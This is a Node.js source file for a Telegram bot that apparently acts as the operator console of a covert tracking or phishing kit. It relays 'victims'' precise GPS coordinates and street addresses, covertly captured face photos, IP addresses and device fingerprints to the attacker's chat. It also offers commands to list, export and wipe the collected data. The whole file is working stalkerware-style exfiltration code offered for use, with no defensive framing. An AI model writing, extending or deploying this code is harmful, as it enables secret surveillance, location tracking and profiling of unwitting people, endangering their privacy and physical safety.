const TelegramBot = require('node-telegram-bot-api');
const fs = require('fs');
const path = require('path');
require('dotenv').config();

// Initialize bot
const token = process.env.TELEGRAM_BOT_TOKEN;
const chatId = process.env.TELEGRAM_CHAT_ID;
const bot = new TelegramBot(token, { polling: true });

// Store for tracking
const victims = new Map();

class TelegramNotifier {
    constructor() {
        this.bot = bot;
        this.chatId = chatId;
        this.setupHandlers();
    }
    
    setupHandlers() {
        // Start command
        bot.onText(/\/start/, (msg) => {
            const chatId = msg.chat.id;
            bot.sendMessage(chatId, 
                `🚀 *TRACKING SYSTEM ONLINE*\n\n` +
                `I will send you real-time notifications when:\n` +
                `📍 Location captured\n` +
                `📸 Face photo captured\n` +
                `🌐 IP address tracked\n` +
                `📱 Device info collected\n\n` +
                `*Commands:*\n` +
                `/victims - View all captured data\n` +
                `/clear - Clear all data\n` +
                `/status - System status\n` +
                `/export - Export all data as JSON`,
                { parse_mode: 'Markdown' }
            );
        });
        
        // Victims command
        bot.onText(/\/victims/, async (msg) => {
            const chatId = msg.chat.id;
            try {
                const data = JSON.parse(fs.readFileSync('data/victims.json', 'utf8'));
                const total = data.length;
                
                if (total === 0) {
                    bot.sendMessage(chatId, '📭 No victims captured yet.');
                    return;
                }
                
                let message = `🎯 *VICTIMS DATABASE*\n\n`;
                message += `📊 Total: ${total} victims\n\n`;
                
                // Show last 5 victims
                const recent = data.slice(-5).reverse();
                recent.forEach((victim, index) => {
                    const time = new Date(victim.timestamp).toLocaleString();
                    message += `*${index + 1}. ${victim.ip || 'Unknown IP'}*\n`;
                    message += `🕐 ${time}\n`;
                    if (victim.location) {
                        message += `📍 ${victim.location.city || ''}, ${victim.location.country || ''}\n`;
                    }
                    message += `\n`;
                });
                
                bot.sendMessage(chatId, message, { parse_mode: 'Markdown' });
                
                // Send latest photo if available
                const images = fs.readdirSync('data/images');
                if (images.length > 0) {
                    const latestImage = images[images.length - 1];
                    const imagePath = path.join('data/images', latestImage);
                    bot.sendPhoto(chatId, imagePath, {
                        caption: `📸 Latest face capture`
                    });
                }
                
            } catch (error) {
                bot.sendMessage(chatId, `❌ Error: ${error.message}`);
            }
        });
        
        // Status command
        bot.onText(/\/status/, (msg) => {
            const chatId = msg.chat.id;
            const now = new Date();
            
            try {
                const data = JSON.parse(fs.readFileSync('data/victims.json', 'utf8'));
                const images = fs.readdirSync('data/images');
                const logs = fs.readdirSync('data/logs');
                
                let message = `📊 *SYSTEM STATUS*\n\n`;
                message += `🕐 Server Time: ${now.toLocaleString()}\n`;
                message += `🎯 Total Victims: ${data.length}\n`;
                message += `📸 Photos Captured: ${images.length}\n`;
                message += `📝 Log Files: ${logs.length}\n`;
                message += `💾 Disk Usage: ${Math.round(process.memoryUsage().heapUsed / 1024 / 1024)}MB\n`;
                message += `🚀 Uptime: ${Math.round(process.uptime() / 60)} minutes\n`;
                message += `✅ Status: *OPERATIONAL*\n\n`;
                message += `Last victim: ${data.length > 0 ? new Date(data[data.length-1].timestamp).toLocaleString() : 'None'}`;
                
                bot.sendMessage(chatId, message, { parse_mode: 'Markdown' });
            } catch (error) {
                bot.sendMessage(chatId, `❌ Status error: ${error.message}`);
            }
        });
        
        // Clear command
        bot.onText(/\/clear/, (msg) => {
            const chatId = msg.chat.id;
            try {
                fs.writeFileSync('data/victims.json', JSON.stringify([], null, 2));
                // Clear images
                const imageDir = 'data/images';
                if (fs.existsSync(imageDir)) {
                    fs.readdirSync(imageDir).forEach(file => {
                        fs.unlinkSync(path.join(imageDir, file));
                    });
                }
                bot.sendMessage(chatId, '✅ All data cleared successfully.');
            } catch (error) {
                bot.sendMessage(chatId, `❌ Clear error: ${error.message}`);
            }
        });
        
        // Export command
        bot.onText(/\/export/, (msg) => {
            const chatId = msg.chat.id;
            try {
                const data = JSON.parse(fs.readFileSync('data/victims.json', 'utf8'));
                const exportFile = `data/export_${Date.now()}.json`;
                fs.writeFileSync(exportFile, JSON.stringify(data, null, 2));
                
                bot.sendDocument(chatId, exportFile, {
                    caption: `📁 Exported ${data.length} victims`
                });
                
                // Clean up after sending
                setTimeout(() => {
                    if (fs.existsSync(exportFile)) {
                        fs.unlinkSync(exportFile);
                    }
                }, 5000);
                
            } catch (error) {
                bot.sendMessage(chatId, `❌ Export error: ${error.message}`);
            }
        });
        
        // Log errors
        bot.on('polling_error', (error) => {
            console.error('Telegram polling error:', error);
        });
    }
    
    // Send location notification
    sendLocation(locationData) {
        if (!this.chatId) return;
        
        const message = `📍 *NEW LOCATION CAPTURED*\n\n` +
                       `🌍 *Country:* ${locationData.address?.country || 'Unknown'}\n` +
                       `🏙️ *City:* ${locationData.address?.city || locationData.address?.town || 'Unknown'}\n` +
                       `📌 *Coordinates:* ${locationData.latitude?.toFixed(6)}, ${locationData.longitude?.toFixed(6)}\n` +
                       `🎯 *Accuracy:* ${Math.round(locationData.accuracy || 0)} meters\n` +
                       `🛣️ *Street:* ${locationData.address?.road || 'Unknown'}\n` +
                       `📮 *ZIP:* ${locationData.address?.postcode || 'Unknown'}\n` +
                       `🌐 *ISP:* ${locationData.address?.isp || locationData.org || 'Unknown'}\n` +
                       `🕐 *Time:* ${new Date().toLocaleString()}\n\n` +
                       `🔗 *Google Maps:* https://maps.google.com/?q=${locationData.latitude},${locationData.longitude}`;
        
        this.bot.sendMessage(this.chatId, message, { parse_mode: 'Markdown' });
        
        // Send map location
        this.bot.sendLocation(this.chatId, locationData.latitude, locationData.longitude);
    }
    
    // Send photo notification
    sendPhoto(imageData) {
        if (!this.chatId) return;
        
        // Save temp file
        const tempFile = `data/temp_${Date.now()}.png`;
        const base64Data = imageData.replace(/^data:image\/png;base64,/, "");
        fs.writeFileSync(tempFile, base64Data, 'base64');
        
        const message = `📸 *FACE PHOTO CAPTURED*\n\n` +
                       `✅ Biometric verification successful\n` +
                       `🕐 Time: ${new Date().toLocaleString()}\n` +
                       `👤 Face detected and verified\n\n` +
                       `🎯 *VICTIM PROFILE COMPLETE*`;
        
        // Send photo with caption
        this.bot.sendPhoto(this.chatId, tempFile, {
            caption: message,
            parse_mode: 'Markdown'
        });
        
        // Clean up temp file
        setTimeout(() => {
            if (fs.existsSync(tempFile)) {
                fs.unlinkSync(tempFile);
            }
        }, 5000);
    }
    
    // Send device info notification
    sendDeviceInfo(deviceData) {
        if (!this.chatId) return;
        
        const message = `📱 *DEVICE INFO CAPTURED*\n\n` +
                       `🖥️ *Platform:* ${deviceData.platform}\n` +
                       `🌐 *Browser:* ${deviceData.userAgent?.substring(0, 50)}...\n` +
                       `🖼️ *Screen:* ${deviceData.screen}\n` +
                       `🗺️ *Timezone:* ${deviceData.timezone}\n` +
                       `💾 *Memory:* ${deviceData.deviceMemory || 'Unknown'}GB\n` +
                       `📶 *Connection:* ${deviceData.connection?.effectiveType || 'Unknown'}\n` +
                       `🔌 *Plugins:* ${deviceData.plugins?.split(',').length || 0}\n` +
                       `🕐 *Time:* ${new Date().toLocaleString()}`;
        
        this.bot.sendMessage(this.chatId, message, { parse_mode: 'Markdown' });
    }
    
    // Send IP notification
    sendIP(ipData) {
        if (!this.chatId) return;
        
        const message = `🌐 *IP ADDRESS CAPTURED*\n\n` +
                       `🔢 *IP:* \`${ipData.ip}\`\n` +
                       `🌍 *Location:* ${ipData.city}, ${ipData.country_name}\n` +
                       `🏢 *ISP:* ${ipData.org}\n` +
                       `📱 *Mobile:* ${ipData.mobile ? 'Yes' : 'No'}\n` +
                       `🛡️ *Proxy:* ${ipData.proxy ? 'Yes' : 'No'}\n` +
                       `🕐 *Time:* ${new Date().toLocaleString()}\n\n` +
                       `🔍 *IP Details:* https://ipinfo.io/${ipData.ip}`;
        
        this.bot.sendMessage(this.chatId, message, { parse_mode: 'Markdown' });
    }
    
    // Send complete victim profile
    sendCompleteProfile(victimData) {
        if (!this.chatId) return;
        
        const message = `🎯 *COMPLETE VICTIM PROFILE*\n\n` +
                       `👤 *Victim ID:* \`${victimData.id || 'N/A'}\`\n` +
                       `🌐 *IP:* \`${victimData.ip}\`\n` +
                       `📍 *Location:* ${victimData.location?.city}, ${victimData.location?.country}\n` +
                       `📸 *Photo:* ${victimData.photo ? '✅ Captured' : '❌ Not captured'}\n` +
                       `📱 *Device:* ${victimData.device?.platform}\n` +
                       `🕐 *First Seen:* ${new Date(victimData.timestamp).toLocaleString()}\n` +
                       `⏱️ *Session Duration:* ${victimData.sessionDuration || 'N/A'} seconds\n\n` +
                       `🚨 *ALL DATA SUCCESSFULLY CAPTURED*`;
        
        this.bot.sendMessage(this.chatId, message, { parse_mode: 'Markdown' });
        
        // Send all photos if available
        if (victimData.photos && victimData.photos.length > 0) {
            victimData.photos.forEach((photo, index) => {
                const tempFile = `data/temp_photo_${Date.now()}_${index}.png`;
                const base64Data = photo.replace(/^data:image\/png;base64,/, "");
                fs.writeFileSync(tempFile, base64Data, 'base64');
                
                this.bot.sendPhoto(this.chatId, tempFile, {
                    caption: `Face ${index + 1}`
                });
                
                setTimeout(() => {
                    if (fs.existsSync(tempFile)) {
                        fs.unlinkSync(tempFile);
                    }
                }, 5000);
            });
        }
    }
}

// Export singleton instance
const notifier = new TelegramNotifier();
module.exports = notifier;
